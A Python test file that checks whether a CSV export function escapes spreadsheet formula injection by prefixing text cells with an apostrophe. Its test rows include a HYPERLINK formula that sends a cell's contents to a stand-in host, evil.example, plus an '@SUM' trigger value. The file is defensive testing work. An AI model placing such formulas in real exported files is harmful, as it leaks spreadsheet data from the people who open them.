"""Offline test for the ops example's CSV export."""

import csv

from report import write_csv


def test_text_from_documents_cannot_become_an_excel_formula(tmp_path):
    path = tmp_path / "records.csv"
    rows = [
        {"employee_name": '=HYPERLINK("http://evil.example/?x="&A1,"Ana")', "amount": -250},
        {"employee_name": "@SUM(A1:A9)", "amount": 4500},
        {"employee_name": "Ana Ferreira", "amount": 1.5},
    ]
    write_csv(path, rows, ["employee_name", "amount"])

    with path.open(encoding="utf-8-sig") as file:
        saved = list(csv.DictReader(file))
    assert saved[0]["employee_name"] == '\'=HYPERLINK("http://evil.example/?x="&A1,"Ana")'
    assert saved[1]["employee_name"] == "'@SUM(A1:A9)"
    assert saved[2]["employee_name"] == "Ana Ferreira"
    # Real numbers are not text from the sender, so they are written unchanged.
    assert [row["amount"] for row in saved] == ["-250", "4500", "1.5"]
